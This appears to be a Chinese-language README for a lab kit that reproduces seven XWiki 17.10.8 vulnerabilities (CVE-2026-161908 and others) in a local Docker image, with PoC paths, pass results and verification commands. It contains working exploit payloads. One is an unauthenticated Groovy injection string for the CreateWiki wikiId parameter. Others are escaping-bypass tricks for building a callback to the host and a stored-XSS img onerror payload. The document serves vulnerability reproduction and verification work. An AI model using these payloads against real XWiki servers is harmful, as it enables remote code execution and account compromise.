# xwiki-platform 17.10.8 漏洞复现交付（CVE-2026-161908 / CVE-2026-161902 / CVE-2026-161577 / CVE-2026-160819 / CVE-2026-161483 / CVE-2026-155749 / CVE-2026-155732）

本目录是交付根目录，包含一个 XWiki Platform（XWiki Standard）17.10.8 的单容器复现镜像
（`role=repro`）和七条漏洞的复现三件套（PoC / PCAP / 报告）：首轮种子 `CVE-2026-161908` 及扩展候选
`CVE-2026-161902`；夜间流水线种子 `CVE-2026-161577` 及扩展候选 `CVE-2026-160819`；夜间流水线种子
`CVE-2026-161483` 及扩展候选 `CVE-2026-155749`、`CVE-2026-155732`（均复用同一镜像）。

| CVE | 类型 | 一句话 |
|---|---|---|
| CVE-2026-161908 | 服务端脚本文本注入 / RCE（特权上下文） | 普通用户（无 script 权限）创建页面名经过构造的页面（内容仅 `{{uiextension id="org.xwiki.platform.notifications.menu" /}}`）；渲染 `XWikiUserNotificationsSheet`（UIX 作者 `xwiki:XWiki.Admin`，programming 权限）时 `$doc.documentReference` 未转义地进入 `{{notificationsEmailPreferences user="..." /}}` 宏参数，页面名中的 `" /}}` 提前闭合宏并注入 `{{cache}}{{groovy}}...{{/groovy}}`，在管理员权限下执行 Groovy/OS 命令 → RCE（GHSA-rjhx-rfp9-55j5 / XWIKI-24225；修复 16.10.18 / 17.10.9 / 18.4.0） |
| CVE-2026-161902 | 未认证泄漏异步渲染内容（可预测 clientId） | 匿名 guest 从公开页面读到异步渲染 clientId 计数上限后，按递增数字扫描 `/asyncrenderer/x?clientId=N&timeout=1`，读到管理员上下文异步渲染的受限页面 HTML（页面 view 仅允许 XWikiAdminGroup，guest 直接访问 401）（GHSA-78q2-g995-mrhh / XWIKI-24438；修复 16.10.18 / 17.10.10 / 18.4.1 / 18.5.0-rc-1；扩展发现自种子） |
| CVE-2026-161577 | 低权限编辑者注入 SSX/JSX（parse=1）对象 → 特权上下文 RCE | 普通账号（仅 edit 权限）通过 REST `POST .../pages/<page>/objects` 给特权作者页面（默认 `Sandbox.TestPage1`，contentAuthor=`XWiki.superadmin`；对象级保存不清除 contentAuthor）加一个 `XWiki.StyleSheetExtension` 对象（`parse=1`、`use=onDemand`）；匿名 guest 直连 `/bin/ssx/Sandbox/TestPage1`，`SxDocumentSource` 以页面 contentAuthor 的 programming rights 解析 Velocity，`$xwiki.parseGroovyFromString` 执行 OS 命令 → RCE（GHSA-hfh8-xhhj-pvqp / XWIKI-24212；修复 16.10.18 / 17.10.9 / 18.4.0） |
| CVE-2026-160819 | 未认证 guest RCE（WikiManager.CreateWiki cleanUp 参数注入） | 匿名 guest 访问 `/bin/view/WikiManager/CreateWiki?step=cleanUp&deleteOk=1&wikiId={{/html}}{{cache}}{{groovy}}print(...){{/groovy}}{{/cache}}{{html}}`：页面正文 `{{velocity}}` 内未转义的 `$request.wikiId` 提前闭合 inline `{{html}}` 宏并注入脚本宏（`{{cache}}` 绕过 nested-script 限制），以页面作者 `XWiki.superadmin` 权限执行 Groovy/OS 命令 → RCE（GHSA-4q5f-cqm8-gc83 / XWIKI-24236；修复 16.10.18 / 17.10.9 / 18.4.0-rc-1；扩展发现自 CVE-2026-161577） |
| CVE-2026-161483 | 服务端脚本宏作者权限错误（WYSIWYG / CKEditor.ContentSheet） | 普通账号（仅 edit 权限）在自有页面内容写入 `{{groovy}}` 脚本宏（无 script 权限）；特权用户（`XWiki.superadmin`）打开构造 URL `/bin/view/Sandbox/WysiwygCVE161483?sheet=CKEditor.ContentSheet` 时，`CKEditor.ContentSheet` 调用 `$services.wysiwyg.toAnnotatedXHTML(...)`；17.10.8 的 `WysiwygEditorScriptService#toAnnotatedXHTML` 未用 `AuthorExecutor` 包裹 `htmlConverter.toHTML`，且 security document 的 content author 被覆盖为当前查看者（superadmin），脚本宏以查看者权限执行 → `"id".execute().text` 回显 OS 命令 → RCE（GHSA-w93w-vrx9-fcvg / XWIKI-24174；修复 16.10.18 / 17.10.10 / 18.4.2 / 18.5.0-rc-1；夜间流水线种子） |
| CVE-2026-155749 | LESS CSS SSX 对象以硬编码 superadmin 作者求值 Velocity → RCE | 普通账号（仅 edit 权限）通过 REST `POST .../pages/<page>/objects` 给自有页面加 `XWiki.StyleSheetExtension` 对象（`contentType=LESS`、`parse=1`、`use=onDemand`）；匿名 guest GET `/bin/ssx/Sandbox/LessRceCVE155749`：`LESSObjectPropertyResourceReference` 未实现 `WikiLESSResourceReference`，`CachedLESSCompiler` 以硬编码 `SUPERADMIN_REFERENCE` 求值 Velocity → `$xwiki.parseGroovyFromString` 执行 OS 命令（GHSA-fr9x-wfq9-386g / XWIKI-24217；修复 16.10.18 / 17.10.9 / 18.4.0-rc-1；扩展发现自 CVE-2026-161483） |
| CVE-2026-155732 | User Mentions 通知中的 mention 引用未转义 → 存储型 XSS | 攻击者（comment 权限）在评论中写 `<img src=x onerror=...>` + `{{mention reference="xwiki:XWiki.<victim>" ... /}}`；被提及用户（PoC 中为管理员）查看通知时，`templates/mentions/mention.vm` 把未转义的 mention quote 直接插入通知 HTML → 存储型 XSS（GHSA-q42w-vr2m-pm82 / XWIKI-24234；修复 16.10.18 / 17.10.9 / 18.4.0-rc-1；扩展发现自 CVE-2026-161483） |

- 详细报告：`REPORT-CVE-2026-161908.md`、`REPORT-CVE-2026-161902.md`、`REPORT-CVE-2026-161577.md`、`REPORT-CVE-2026-160819.md`、`REPORT-CVE-2026-161483.md`、`REPORT-CVE-2026-155749.md`、`REPORT-CVE-2026-155732.md`
- PoC：`poc/cve-2026-161908.py`、`poc/cve-2026-161902.py`、`poc/cve-2026-161577.py`、`poc/cve-2026-160819.py`、`poc/cve-2026-161483.py`、`poc/cve-2026-155749.py`、`poc/cve-2026-155732.py`
- 证据：`evidence/CVE-2026-161908.pcap`、`evidence/CVE-2026-161902.pcap`、`evidence/CVE-2026-161577.pcap`、`evidence/CVE-2026-160819.pcap`、`evidence/CVE-2026-161483.pcap`、`evidence/CVE-2026-155749.pcap`、`evidence/CVE-2026-155732.pcap`（帧数/sha256 见
  `evidence/SHA256SUMS`、`evidence/MAP.tsv` 与 `MANIFEST.json`）
- 扩展检索：`docs/CVE-2026-161908-nvd-candidates.md`、`docs/CVE-2026-161577-nvd-candidates.md`、`docs/CVE-2026-161483-nvd-candidates.md`
- 外部镜像 tar：`docker_tar/xwiki-17.10.8.tar`（不在交付目录内；sha256/字节数以 `MANIFEST.json`
  的 `image.tar_sha256` / `image.tar_bytes` 为准）

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-161908 | PASS | 632 | evidence/CVE-2026-161908.pcap | poc/cve-2026-161908.py | REPORT-CVE-2026-161908.md | regular user NotifAttacker (no script right) created page Sandbox.<crafted name>.WebHome via REST with content {{uiextension id="org.xwiki.platform.notifications.menu" /}}; viewing it (HTTP 200) rendered XWikiUserNotificationsSheet with the crafted $doc.documentReference and executed the injected {{cache}}{{groovy}} payload with the UIX author's (Admin) rights: response contains PWN-XWIKI24225-RV-9c224423aa1f407b60d86703 and shell output (uid=..gid=..), callback hits ['/cb-RV-9c224423aa1f407b60d86703', '/cb-RV-9c224423aa1f407b60d86703', '/cb-RV-9c224423aa1f407b60d86703', '/cb-RV-9c224423aa1f407b60d86703', '/cb-RV-9c224423aa1f407b60d86703']; controls: same macro under a benign page name had marker=False, and a direct {{groovy}} macro in the attacker's own page was refused=True (executed=False; regular user has no script right) |
| CVE-2026-161902 | PASS | 416 | evidence/CVE-2026-161902.pcap | poc/cve-2026-161902.py | REPORT-CVE-2026-161902.md | guest (no account/session) read the asynchronously rendered HTML of an admin page render via the predictable numeric async clientId: guest ceiling=54 from /bin/view/Main/ placeholder, swept /asyncrenderer/x?clientId=<N>&timeout=1 as anonymous and got '<p>ASYNC-LEAK-RV-711fdd759538d84fb0d442e0 RENDERED-AS=XWiki.superadmin</p>' at clientId=57 (victim placeholder clientId=57); the page Sandbox.AsyncLeakCVE161902 is view-restricted to XWikiAdminGroup and guest direct view returned HTTP 401 with marker=False; the async payload renders as superadmin (privileged context) |
| CVE-2026-161577 | PASS | 558 | evidence/CVE-2026-161577.pcap | poc/cve-2026-161577.py | REPORT-CVE-2026-161577.md | regular user SxAttacker (no script right) POSTed an XWiki.StyleSheetExtension object (parse=1, use=onDemand, cache=default, contentType=CSS, Velocity code calling $xwiki.parseGroovyFromString) to privileged-authored page Sandbox.TestPage1 (contentAuthor stays XWiki.superadmin because object-only saves do not dirty content); anonymous guest GET /bin/ssx/Sandbox/TestPage1 returned HTTP 200 with 'PWN-XWIKI24212-RV-5d43da95e4701a54af03c6ad PROG=true OS=[uid=0(root) gid=0(root) groups=0(root)]' -> the Velocity ran with the page content author's programming rights and executed the OS command 'id': uid=0(root) gid=0(root) groups=0(root); controls: same SSX payload on the attacker's own page had programming=False and uid_output=False (no escalation), and a direct {{groovy}} in the attacker's own page was refused=True (executed=False) |
| CVE-2026-160819 | PASS | 354 | evidence/CVE-2026-160819.pcap | poc/cve-2026-160819.py | REPORT-CVE-2026-160819.md | anonymous guest (no account/session) requested /bin/view/WikiManager/CreateWiki with wikiId={{/html}}{{cache}}{{groovy}}print(<marker>+'id'.execute().text){{/groovy}}{{/cache}}{{html}}; the page WikiManager.CreateWiki (content author XWiki.superadmin, programming rights) rendered the injected script macro and executed the OS command 'id' with the page author's rights: response contains 'PWN-XWIKI24236-RV-a66d604c3a9b2e3b8a7469e6 OS=[uid=0(root) gid=0(root) groups=0(root)<br/>]' (HTTP 200); controls: benign wikiId executed=False, groovy without {{/html}} break-out executed=False, break-out without {{cache}} executed=False (nested-script refusal=True) |
| CVE-2026-161483 | PASS | 646 | evidence/CVE-2026-161483.pcap | poc/cve-2026-161483.py | REPORT-CVE-2026-161483.md | regular user Wysiwyg161483 (edit right, no script right) PUT page Sandbox.WysiwygCVE161483 with a {{groovy}} script macro; privileged user superadmin opening the crafted URL /bin/view/Sandbox/WysiwygCVE161483?sheet=CKEditor.ContentSheet executed the macro in the viewer's (superadmin) context and ran the OS command 'id': response contains 'PWN-XWIKI24174-8327c46343f2d2828514d8ff-VR USER=xwiki:XWiki.superadmin OS=[uid=.. gid=..]' (HTTP 200); controls: attacker plain view executed=False (refused=True), attacker sheet view executed=False (refused=True), superadmin plain view (no sheet) executed=False (refused=True) |
| CVE-2026-155749 | PASS | 672 | evidence/CVE-2026-155749.pcap | poc/cve-2026-155749.py | REPORT-CVE-2026-155749.md | regular user LessAttacker155749 (edit right, no script right) POSTed an XWiki.StyleSheetExtension object with contentType=LESS and parse=1 (Velocity code calling $xwiki.parseGroovyFromString) on page Sandbox.LessRceCVE155749; guest GET /bin/ssx/Sandbox/LessRceCVE155749 returned the LESS-compiled response '.pwnx{content:"PWN-XWIKI24217-c5bbb3fdfa944d695e902fe3-VR OS=[uid=0(root) gid=0(root) groups=0(root)]"}' -> arbitrary OS command 'id' executed with the LESS compiler's hardcoded SUPERADMIN_REFERENCE author (LESSObjectPropertyResourceReference lacks WikiLESSResourceReference); controls: attacker direct {{groovy}} executed=False (refused=True), SSX CSS parse=1 executed=False/False (marker/uid), SSX LESS parse=0 executed=False/False |
| CVE-2026-155732 | PASS | 1037 | evidence/CVE-2026-155732.pcap | poc/cve-2026-155732.py | REPORT-CVE-2026-155732.md | regular user MentionAttacker155732 (comment right) POSTed a comment mentioning MentionVictim155732 (administrator) with the XWiki 2.1 text '<img src=x onerror="alert('PWN-XWIKI24234-RV-96143749bcb2601e042baecc')">'; the mentioned user's notifications REST response (/rest/notifications?useUserPreferences=true) rendered the mention quote UNESCAPED: <blockquote class="mention-quote"> contains raw '<img src=x onerror="alert('PWN-XWIKI24234-RV-96143749bcb2601e042baecc')">' (nonce marker PWN-XWIKI24234-RV-96143749bcb2601e042baecc) -> stored XSS in the victim's browser; controls: benign mention quote 'hello @MentionVictim155732' has no raw HTML, attacker notifications contain no payload |

总计 7 条：PASS=7 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 1. 交付物与镜像

交付目录内容：

```
MANIFEST.json                  交付契约（镜像 digest、tar sha256/size、CVE 证据绑定）
README.md                      本文件
REPORT-CVE-2026-161908.md      种子复现报告（首轮）
REPORT-CVE-2026-161902.md      扩展候选复现报告（首轮）
REPORT-CVE-2026-161577.md      夜间流水线种子复现报告（w008，复用同一镜像）
REPORT-CVE-2026-160819.md      扩展候选复现报告（发现自 CVE-2026-161577）
poc/cve-2026-161908.py         PoC（纯 Python 标准库）
poc/cve-2026-161902.py         PoC（纯 Python 标准库）
poc/cve-2026-161577.py         PoC（纯 Python 标准库）
poc/cve-2026-160819.py         PoC（纯 Python 标准库）
evidence/CVE-2026-161908.pcap  抓包证据（种子）
evidence/CVE-2026-161902.pcap  抓包证据（扩展候选）
evidence/CVE-2026-161577.pcap  抓包证据（夜间流水线种子）
evidence/CVE-2026-160819.pcap  抓包证据（扩展候选）
evidence/SHA256SUMS / MAP.tsv  证据校验和与抓包溯源
docs/CVE-2026-161908-nvd-candidates.md   扩展检索候选文档（首轮）
docs/CVE-2026-161577-nvd-candidates.md   扩展检索候选文档（夜间流水线种子）
REPORT-CVE-2026-161483.md      夜间流水线种子复现报告（w017，复用同一镜像）
REPORT-CVE-2026-155749.md      扩展候选复现报告（发现自 CVE-2026-161483）
REPORT-CVE-2026-155732.md      扩展候选复现报告（发现自 CVE-2026-161483）
poc/cve-2026-161483.py         PoC（纯 Python 标准库）
poc/cve-2026-155749.py         PoC（纯 Python 标准库）
poc/cve-2026-155732.py         PoC（纯 Python 标准库）
evidence/CVE-2026-161483.pcap  抓包证据（夜间流水线种子）
evidence/CVE-2026-155749.pcap  抓包证据（扩展候选）
evidence/CVE-2026-155732.pcap  抓包证据（扩展候选）
docs/CVE-2026-161483-nvd-candidates.md   扩展检索候选文档（夜间流水线种子）
```

镜像（单容器，role=repro）：基于官方 `xwiki:17.10.8`（Tomcat 10.1 + JDK 21 + XWiki 17.10.8 WAR）的
单容器配方（同容器内加装 MariaDB 10.11），镜像里**预置了已完成 XWiki Standard Flavor 17.10.8 安装的
数据库与 permanent 目录**（构建时用 nexus.xwiki.org 做过一次非交互 Distribution Wizard 安装，随后停止
容器并 `docker commit`、再拍平为单层），因此交付镜像首次启动约 30–50 秒即可用，且不再依赖外网。

- 最终交付镜像：`xwiki:17.10.8`（本机实际仓库名带私有前缀，见下），
  `image.digest = sha256:9220620358bb94575aabbd449e2d29e0f85217750fb130b06ea254b049fe68ca`；
  `docker image inspect .Size = 1,929,109,487` 字节（约 1.93GB）。
- 外部交付 tar：`docker_tar/xwiki-17.10.8.tar`，1,947,146,240 字节，
  `tar_sha256 = bf578c0fd55be894dd836e8225d6d14809c7607bd39906cedb151713058b11dd`。
- 镜像名按内部约定为 `<镜像前缀>/xwiki:17.10.8`（交付文档中不写死该前缀）；导入后自发现：

```bash
docker load -i <外部目录>/xwiki-17.10.8.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep 'xwiki:17\.10\.8$' | head -1)
echo "$IMG"
docker image inspect --format '{{.Id}}' "$IMG"   # 应与 MANIFEST.json 的 image.digest 一致
```

### 镜像瘦身记录

镜像在构建后做过一次「flatten（docker export 单层化）+ docker import 保留配置」的瘦身：
镜像 digest 由 `e719f439…`（baked）变为 `92206203…`（最终），镜像大小由 2,062,684,469 字节降为
1,929,109,487 字节（rootfs 文件不变，仅去掉多层 tar 冗余）。`slimming` 块记录
`before_bytes=2062684469`、`after_bytes=1929109487`、`verified_digest=92206203…`，
详见 `MANIFEST.json`。

## 2. 启动（一键，端口只绑 127.0.0.1）

```bash
docker run -d --name xwiki-cve161908-17108 -p 127.0.0.1:17108:8080 "$IMG"
until curl -s -o /dev/null -w '%{http_code}' --noproxy '*' http://127.0.0.1:17108/bin/view/Main/ | grep -q 200; do sleep 5; done
```

- 容器内同时启动 MariaDB（127.0.0.1:3306，库/用户 `xwiki`/`xwiki`，root 仅 unix socket）和 XWiki
  （Tomcat 8080，ROOT 上下文，URL 无 `/xwiki` 前缀）。
- 镜像里预置的初始状态：XWiki Standard Flavor 17.10.8 已安装、匿名可访问 `/bin/view/Main/`，
  尚未有任何攻击者账号/页面（PoC 自己通过注册页创建普通账号 `XWiki.NotifAttacker`；
  CVE-2026-161577 的 PoC 注册 `XWiki.SxAttacker`）。
- 资源：`JAVA_OPTS=-Xms512m -Xmx1400m`。
- **默认口令/危险服务声明**：本镜像仅供本地离线复现实验，启用了 `xwiki.superadminpassword=system`
  （`xwiki.cfg`）且数据库口令为弱口令 `xwiki`；示例只绑定 `127.0.0.1`。`-p 8080:8080` 会默认发布到
  宿主所有接口，**严禁暴露到公网或不可信网络**，实验结束请 `docker rm -f xwiki-cve161908-17108`。

## 3. 验证方式

```bash
bash <kit>/scripts/clean-delivery.sh <项目根> --tar-dir <外部tar目录>   # 末行 CLEAN_DELIVERY: PASS
bash <kit>/scripts/repro-verify.sh poc/cve-2026-161908.py \
    --target http://127.0.0.1:17108 --cve CVE-2026-161908 \
    --capture-filter "tcp port 17108 or tcp port 18997" --timeout 300
# 末行：REPRO_VERIFY: PASS
bash <kit>/scripts/repro-verify.sh poc/cve-2026-161902.py \
    --target http://127.0.0.1:17108 --cve CVE-2026-161902 \
    --capture-filter "tcp port 17108" --timeout 300
# 末行：REPRO_VERIFY: PASS（扩展候选，同一镜像/实例）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-161577.py \
    --target http://127.0.0.1:17108 --cve CVE-2026-161577 \
    --capture-filter "tcp port 17108" --timeout 300
# 末行：REPRO_VERIFY: PASS（夜间流水线种子，同一镜像）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-160819.py \
    --target http://127.0.0.1:17108 --cve CVE-2026-160819 \
    --capture-filter "tcp port 17108" --timeout 300
# 末行：REPRO_VERIFY: PASS（扩展候选，发现自 CVE-2026-161577，同一镜像）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-161483.py \
    --target http://127.0.0.1:17483 --cve CVE-2026-161483 \
    --capture-port 17483 --timeout 300
# 末行：REPRO_VERIFY: PASS（夜间流水线种子，同一镜像）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-155749.py \
    --target http://127.0.0.1:17483 --cve CVE-2026-155749 \
    --capture-port 17483 --timeout 300
# 末行：REPRO_VERIFY: PASS（扩展候选，发现自 CVE-2026-161483，同一镜像）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-155732.py \
    --target http://127.0.0.1:17483 --cve CVE-2026-155732 \
    --capture-port 17483 --timeout 300
# 末行：REPRO_VERIFY: PASS（扩展候选，发现自 CVE-2026-161483，同一镜像）
```

## 4. 构建脚本（重建镜像）

构建材料在旁边的 `_build/docker/`（`clean-delivery.sh` 归档）：

- `Dockerfile`、`configure-xwiki.sh`、`start-xwiki.sh`：单容器配方（官方 `xwiki:17.10.8` + 同容器
  MariaDB + 非交互 Distribution Wizard 配置）。
- `bake.sh`、`flatten.py`：构建基础镜像 → 起容器等待 Flavor 安装完成 → 停止并 commit →
  `docker export` + `docker import` 拍平成最终镜像。

```bash
cd <项目>_build/docker
./bake.sh
```

镜像相对官方 `xwiki:17.10.8` 的改动（XWiki 版本代码未改，Flavor 为 17.10.8 官方版）：

- `apt-get install mariadb-server`，由 `start-xwiki.sh` 启动同容器 MariaDB 并建库（utf8mb4_bin）/用户，
  授予 PROCESS 权限；
- `hibernate.cfg.xml` 的占位符指向 `127.0.0.1/xwiki`；
- `xwiki.cfg` 启用 `xwiki.superadminpassword=system`；
- `xwiki.properties` 追加：`environment.permanentDirectory=/var/lib/xwiki-data`（放在基础镜像
  `VOLUME /usr/local/xwiki` 之外的路径，使 bake 时的 Flavor 安装数据能被 commit 捕获）、
  `openoffice.autoStart=false`、`distribution.job.interactive=false`、
  `distribution.defaultUI=org.xwiki.platform:xwiki-platform-distribution-flavor-mainwiki/17.10.8`。

## 5. 已知现象与边界

- 交付镜像预置了 Flavor，全新容器启动约 30–50 秒可用（离线，不访问 nexus.xwiki.org）。
- PoC 的注入载荷需要绕开 `DocumentReference.toString()` 对页面名中 `.`（以及 space 名中 `:`）的反斜杠
  转义：Groovy 代码用 `(char)46` 构造 `.` 变量并通过脚本绑定方法 `evaluate(...)` 在运行时拼出真正的
  载荷（`"id".execute().text`）；回调 URL 用 `(char)58` 构造 `:`、用整数形式 IPv4 `2886795265`
  （= 172.17.0.1）避免出现点号。
- 两条对照（同普通用户的正常页面名触发不执行；同普通用户在自己页面直接写 `{{groovy}}` 被拒）都在 PoC
  内自动断言，输出见报告 §6。
- 未构建 17.10.9 修复版镜像做端到端对照；修复依据上游提交静态 diff（`$services.rendering.escape(...)`）。
- 未验证 guest/匿名编辑配置下的触发（公告提到 guest；默认配置匿名无编辑权）。
- CVE-2026-161577（同镜像）：普通账号（PoC 注册 `XWiki.SxAttacker`，无 script 权限）通过 REST
  `POST /rest/wikis/xwiki/spaces/Sandbox/pages/TestPage1/objects` 给默认特权作者页面
  `Sandbox.TestPage1`（`contentAuthor` 保持 `XWiki.superadmin`——对象级保存不改 contentAuthor）
  加 `XWiki.StyleSheetExtension`（`parse=1`、`use=onDemand`、`cache=default`、`contentType=CSS`），
  再以匿名 guest 直连 `/bin/ssx/Sandbox/TestPage1` 触发；对照（同一载荷加在自有页面 → `PROG=false`、
  无命令输出；自有页面直接 `{{groovy}}` 被拒）在 PoC 内自动断言。
- CVE-2026-160819（同镜像）：纯匿名 guest、无需任何账号；`deleteOk=1` 分支只显示消息（不会调用
  `deleteWiki`）；整页在 `{{velocity}}` 内，注入的 `{{groovy}}` 需包 `{{cache}}` 才能避开
  nested-script 限制；三条对照（正常 wikiId / 无 `{{/html}}` 破出 / 无 `{{cache}}`）均在 PoC 内断言。
- CVE-2026-161483（同镜像）：普通账号（PoC 注册 `XWiki.Wysiwyg161483`，仅 edit 权限）在自有页面内容写
  `{{groovy}}` 脚本宏；特权用户 `superadmin`（镜像文档化启用 `xwiki.superadminpassword=system`，
  模拟公告中的管理员）打开构造 URL `/bin/view/Sandbox/WysiwygCVE161483?sheet=CKEditor.ContentSheet` 时，
  `WysiwygEditorScriptService#toAnnotatedXHTML` 未用 `AuthorExecutor` 包裹 `htmlConverter.toHTML`，
  security document 的 content author 被覆盖为当前查看者 → 宏以查看者（superadmin）权限执行 `id` → RCE。
  三条对照（攻击者 plain view / 攻击者 sheet view / superadmin 不带 sheet 的 plain view）均被拒。
- CVE-2026-155749（同镜像）：普通账号（`XWiki.LessAttacker155749`）通过 REST POST 在自己页面加
  `XWiki.StyleSheetExtension` 对象（`contentType=LESS`、`parse=1`），匿名 guest GET
  `/bin/ssx/Sandbox/LessRceCVE155749`：`LESSObjectPropertyResourceReference` 未实现
  `WikiLESSResourceReference`，`CachedLESSCompiler` 以 `SUPERADMIN_REFERENCE` 求值 Velocity →
  Groovy 执行 `id`。对照（自有页面直接 `{{groovy}}` 被拒 / SSX `contentType=CSS, parse=1` 不执行 /
  SSX `contentType=LESS, parse=0` 不执行）在 PoC 内断言。
- CVE-2026-155732（同镜像）：普通账号（comment 权限）在评论中写 HTML 载荷 + `{{mention ...}}`，被提及的
  管理员用户在通知（`/rest/notifications?useUserPreferences=true`，通知托盘所用端点）中收到未转义的
  quote HTML（`<img src=x onerror=...>`）→ 存储型 XSS；对照（良性 mention quote 无 HTML、攻击者自己的
  通知无载荷）在 PoC 内断言。该 Flavor 默认 `quoteActivated=1`；镜像内置 `superadmin` 为伪用户、无通知
  偏好，PoC 用注册用户并在测试准备阶段由 superadmin 将其加入 `XWikiAdminGroup` 作为管理员受害者。
- 详细边界见各报告：`REPORT-CVE-2026-161908.md` §2、§7；`REPORT-CVE-2026-161577.md` §2、§7；
  `REPORT-CVE-2026-160819.md` §2、§7；`REPORT-CVE-2026-161483.md` §2、§7；
  `REPORT-CVE-2026-155749.md` §2、§7；`REPORT-CVE-2026-155732.md` §2、§7。
